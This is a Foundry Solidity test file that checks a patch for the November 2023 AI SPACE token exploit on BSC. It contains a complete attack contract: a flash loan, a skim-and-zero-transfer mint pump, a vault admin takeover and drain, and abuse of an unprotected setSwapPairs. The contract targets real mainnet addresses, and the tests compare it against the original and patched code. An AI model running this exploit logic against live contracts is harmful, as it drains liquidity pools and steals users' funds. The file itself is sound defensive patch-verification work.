// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the AI SPACE (AIS_TOKEN) exploit (Nov 2023, BSC).
//
// The fix (patch/fix.diff), three lines of AISPACE:
//   - _transferAIS() adds to PendingBrun instead of overwriting it (two lines), so a
//     zero-value transfer to or from the pair can no longer erase a pending burn while
//     the PendingMint accrual it was meant to pay for stays;
//   - setSwapPairs() gets back its commented-out onlyOwner, so nobody can flag their own
//     address as a "pair" and move tokens through the unchecked Pairs[from] branch.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-AIS_exp --match-path test/AIS_patch.sol -vv

interface IAISToken is IERC20 {
    function setSwapPairs(address _address) external;
    function harvestMarket() external;
    function owner() external view returns (address);
    function Pairs(address) external view returns (bool);
    function PendingBrun(address) external view returns (uint256);
    function PendingMint() external view returns (uint256);
    function MintPosition() external view returns (uint256);
    function MarketAddress() external view returns (address);
}

interface IMarketVaultLike {
    function setAdmin(address _admin) external;
    function transferToken(address _from, address _to, uint256 _tokenId) external;
}

IERC20 constant USDT_TOKEN = IERC20(0x55d398326f99059fF775485246999027B3197955);
IAISToken constant AIS_TOKEN = IAISToken(0x6844Ef18012A383c14E9a76a93602616EE9d6132);
Uni_Pair_V3 constant POOL = Uni_Pair_V3(0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0x1219F2699893BD05FE03559aA78e0923559CF0cf);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IMarketVaultLike constant VAULT = IMarketVaultLike(0xFFAc2Ed69D61CF4a92347dCd394D36E32443D9d7);

/// The DeFiHackLabs attack from test/AIS_exp.sol (same calls, same amounts), moved into its
/// own contract so it can run against both versions. With `selfAsPair = false` it skips
/// `setSwapPairs(self)` and sells only as much AIS as the sell branch's 111% check allows:
/// the attack without the access-control bug.
contract AISAttacker {
    bool public immutable selfAsPair;

    constructor(bool _selfAsPair) {
        selfAsPair = _selfAsPair;
    }

    function run() external {
        USDT_TOKEN.approve(address(ROUTER), type(uint256).max);
        AIS_TOKEN.approve(address(ROUTER), type(uint256).max);
        POOL.flash(address(this), 3_000_000 ether, 0, new bytes(1));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes memory) external {
        swap(3_000_000 ether, address(USDT_TOKEN), address(AIS_TOKEN));

        PAIR.skim(address(this));
        for (uint256 i = 0; i < 100; i++) {
            uint256 balance = AIS_TOKEN.balanceOf(address(this));
            AIS_TOKEN.transfer(address(PAIR), balance * 90 / 100);
            AIS_TOKEN.transfer(address(PAIR), 0);
            PAIR.skim(address(this));
            PAIR.skim(address(this));
        }

        AIS_TOKEN.harvestMarket();
        VAULT.setAdmin(address(this));

        uint256 amount = AIS_TOKEN.balanceOf(address(VAULT)) * 90 / 100;
        VAULT.transferToken(address(AIS_TOKEN), address(this), amount);

        if (selfAsPair) {
            AIS_TOKEN.setSwapPairs(address(this));
            AIS_TOKEN.transfer(address(PAIR), AIS_TOKEN.balanceOf(address(this)));
        } else {
            // Sell branch: balanceOf(from) must exceed value * 111 / 100.
            AIS_TOKEN.transfer(address(PAIR), AIS_TOKEN.balanceOf(address(this)) * 100 / 112);
        }
        AIS_TOKEN.transfer(address(PAIR), 0);
        swap(0, address(AIS_TOKEN), address(USDT_TOKEN));

        USDT_TOKEN.transfer(address(POOL), 3_000_000 ether + fee0);
    }

    function swap(uint256 amountIn, address tokenIn, address tokenOut) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}

/// The pump half of the attack with the attacker's own USDT_TOKEN instead of a flash loan, so the
/// state after harvestMarket() and the vault drain can be inspected.
contract AISPumper {
    function pumpAndHarvest() external returns (uint256 boughtAIS, uint256 minted, uint256 stolen) {
        USDT_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_TOKEN);
        path[1] = address(AIS_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            USDT_TOKEN.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        PAIR.skim(address(this));
        boughtAIS = AIS_TOKEN.balanceOf(address(this));

        for (uint256 i = 0; i < 100; i++) {
            uint256 balance = AIS_TOKEN.balanceOf(address(this));
            AIS_TOKEN.transfer(address(PAIR), balance * 90 / 100);
            AIS_TOKEN.transfer(address(PAIR), 0);
            PAIR.skim(address(this));
            PAIR.skim(address(this));
        }

        uint256 vaultBefore = AIS_TOKEN.balanceOf(address(VAULT));
        AIS_TOKEN.harvestMarket();
        minted = AIS_TOKEN.balanceOf(address(VAULT)) - vaultBefore;
        VAULT.setAdmin(address(this));
        stolen = AIS_TOKEN.balanceOf(address(VAULT)) * 90 / 100;
        VAULT.transferToken(address(AIS_TOKEN), address(this), stolen);
    }
}

contract AISPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6844ef18012a383c14e9a76a93602616ee9d6132.hex";
    bytes4 constant OWNABLE_UNAUTHORIZED = bytes4(keccak256("OwnableUnauthorizedAccount(address)"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 33_916_687);
        vm.label(address(USDT_TOKEN), "USDT");
        vm.label(address(AIS_TOKEN), "AIS");
        vm.label(address(POOL), "pool");
        vm.label(address(PAIR), "usdt_ais pair");
        vm.label(address(ROUTER), "router");
        vm.label(address(VAULT), "MarketVault");
    }

    function _applyPatch() internal {
        vm.etch(address(AIS_TOKEN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---------------------------------------------------------------- controls (original code)

    /// Control: the original attack drains the AIS/USDT_TOKEN pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT_TOKEN.balanceOf(address(PAIR));
        AISAttacker attacker = new AISAttacker(true);
        attacker.run();
        uint256 profit = USDT_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT_TOKEN.balanceOf(address(PAIR)), 18);
        assertGt(profit, 60_000 ether, "vulnerable AIS: the attack should profit ~60,686 USDT");
    }

    /// Control: on the original code the attack does not need setSwapPairs at all. Selling only
    /// what the 111% check allows still drains the pair, so restoring onlyOwner alone would not
    /// be a fix.
    function test_vulnerable_variantWithoutSetSwapPairsStillProfits() public {
        AISAttacker attacker = new AISAttacker(false);
        attacker.run();
        uint256 profit = USDT_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable, no setSwapPairs: attacker USDT profit", profit, 18);
        assertGt(profit, 50_000 ether, "the variant should still profit on the original code");
    }

    /// Control: the pump mints far more AIS than it costs the attacker.
    function test_vulnerable_pumpMintsUnbackedAIS() public {
        AISPumper pumper = new AISPumper();
        deal(address(USDT_TOKEN), address(pumper), 3_000_000 ether);
        (uint256 bought, uint256 minted, uint256 stolen) = pumper.pumpAndHarvest();
        emit log_named_decimal_uint("vulnerable: AIS bought", bought, 18);
        emit log_named_decimal_uint("vulnerable: AIS minted to the vault", minted, 18);
        emit log_named_decimal_uint("vulnerable: AIS taken from the vault", stolen, 18);
        emit log_named_decimal_uint("vulnerable: attacker AIS balance at the end", AIS_TOKEN.balanceOf(address(pumper)), 18);
        assertGt(AIS_TOKEN.balanceOf(address(pumper)), bought * 10, "the pump should multiply the attacker's AIS");
    }

    // ---------------------------------------------------------------- patched code

    /// The same attack against the patched AIS: it reverts, the pair keeps its USDT_TOKEN and no AIS is minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT_TOKEN.balanceOf(address(PAIR));
        uint256 supplyBefore = AIS_TOKEN.totalSupply();
        AISAttacker attacker = new AISAttacker(true);

        vm.expectRevert(abi.encodeWithSelector(OWNABLE_UNAUTHORIZED, address(attacker)));
        attacker.run();

        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT_TOKEN.balanceOf(address(PAIR)), 18);
        assertEq(USDT_TOKEN.balanceOf(address(PAIR)), pairUsdtBefore, "pair must keep its USDT");
        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(AIS_TOKEN.totalSupply(), supplyBefore, "no AIS minted");
    }

    /// Without setSwapPairs, the attack also fails on the patched code: the pending burns now add
    /// up, so the pump shrinks the attacker's AIS instead of minting free AIS, and the final sell
    /// cannot repay the flash loan.
    function test_patched_variantWithoutSetSwapPairsBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT_TOKEN.balanceOf(address(PAIR));
        AISAttacker attacker = new AISAttacker(false);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        assertEq(USDT_TOKEN.balanceOf(address(PAIR)), pairUsdtBefore, "pair must keep its USDT");
        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "attacker must not profit");
    }

    /// The pump is no longer free: each accrual to PendingMint is matched by a larger pending burn
    /// on the attacker, so even with the vault's AIS the attacker ends with less AIS than it bought.
    function test_patched_pumpMintIsBackedByBurn() public {
        _applyPatch();
        AISPumper pumper = new AISPumper();
        deal(address(USDT_TOKEN), address(pumper), 3_000_000 ether);
        (uint256 bought, uint256 minted, uint256 stolen) = pumper.pumpAndHarvest();
        uint256 endBalance = AIS_TOKEN.balanceOf(address(pumper));
        emit log_named_decimal_uint("patched: AIS bought", bought, 18);
        emit log_named_decimal_uint("patched: AIS minted to the vault", minted, 18);
        emit log_named_decimal_uint("patched: AIS taken from the vault", stolen, 18);
        emit log_named_decimal_uint("patched: attacker pending burn", AIS_TOKEN.PendingBrun(address(pumper)), 18);
        emit log_named_decimal_uint("patched: attacker AIS balance at the end", endBalance, 18);
        assertLt(endBalance, bought, "the pump must cost the attacker AIS");
        assertGe(AIS_TOKEN.PendingBrun(address(pumper)), minted, "the pending burn must cover the mint");
    }

    /// Honest use still works: buy and sell through the router, transfer to a friend (which
    /// executes the accumulated pending burn), and the owner can still register a pair.
    function test_patched_buySellTransferAndOwnerSetSwapPairs() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(USDT_TOKEN), alice, 1_000 ether);

        address[] memory buyPath = new address[](2);
        buyPath[0] = address(USDT_TOKEN);
        buyPath[1] = address(AIS_TOKEN);
        address[] memory sellPath = new address[](2);
        sellPath[0] = address(AIS_TOKEN);
        sellPath[1] = address(USDT_TOKEN);

        vm.startPrank(alice);
        USDT_TOKEN.approve(address(ROUTER), type(uint256).max);
        AIS_TOKEN.approve(address(ROUTER), type(uint256).max);

        // Buy: 5% of the AIS received is pending burn.
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000 ether, 0, buyPath, alice, block.timestamp);
        uint256 pendingAfterBuy = AIS_TOKEN.PendingBrun(alice);
        uint256 got = AIS_TOKEN.balanceOf(alice) + pendingAfterBuy;
        assertGt(got, 0, "alice received AIS");
        assertEq(pendingAfterBuy, got * 5 / 100, "buy: 5% pending burn");

        // Sell a third: 10% of the sold amount is ADDED to the pending burn (was overwritten before).
        uint256 sell = AIS_TOKEN.balanceOf(alice) / 3;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sell, 0, sellPath, alice, block.timestamp);
        assertGt(USDT_TOKEN.balanceOf(alice), 0, "alice got USDT for the sale");
        assertEq(AIS_TOKEN.PendingBrun(alice), pendingAfterBuy + sell * 10 / 100, "sell: pending burns add up");

        // A normal transfer executes the pending burn and clears it.
        uint256 pending = AIS_TOKEN.PendingBrun(alice);
        uint256 supplyBefore = AIS_TOKEN.totalSupply();
        AIS_TOKEN.transfer(bob, 1 ether);
        vm.stopPrank();
        assertEq(AIS_TOKEN.PendingBrun(alice), 0, "pending burn executed");
        assertEq(AIS_TOKEN.totalSupply(), supplyBefore - pending, "supply shrinks by the pending burn");
        assertEq(AIS_TOKEN.balanceOf(bob), 1 ether, "bob received the AIS");

        // setSwapPairs: owner only.
        vm.prank(bob);
        vm.expectRevert(abi.encodeWithSelector(OWNABLE_UNAUTHORIZED, bob));
        AIS_TOKEN.setSwapPairs(bob);
        vm.prank(AIS_TOKEN.owner());
        AIS_TOKEN.setSwapPairs(bob);
        assertTrue(AIS_TOKEN.Pairs(bob), "owner can still register a pair");
    }
}
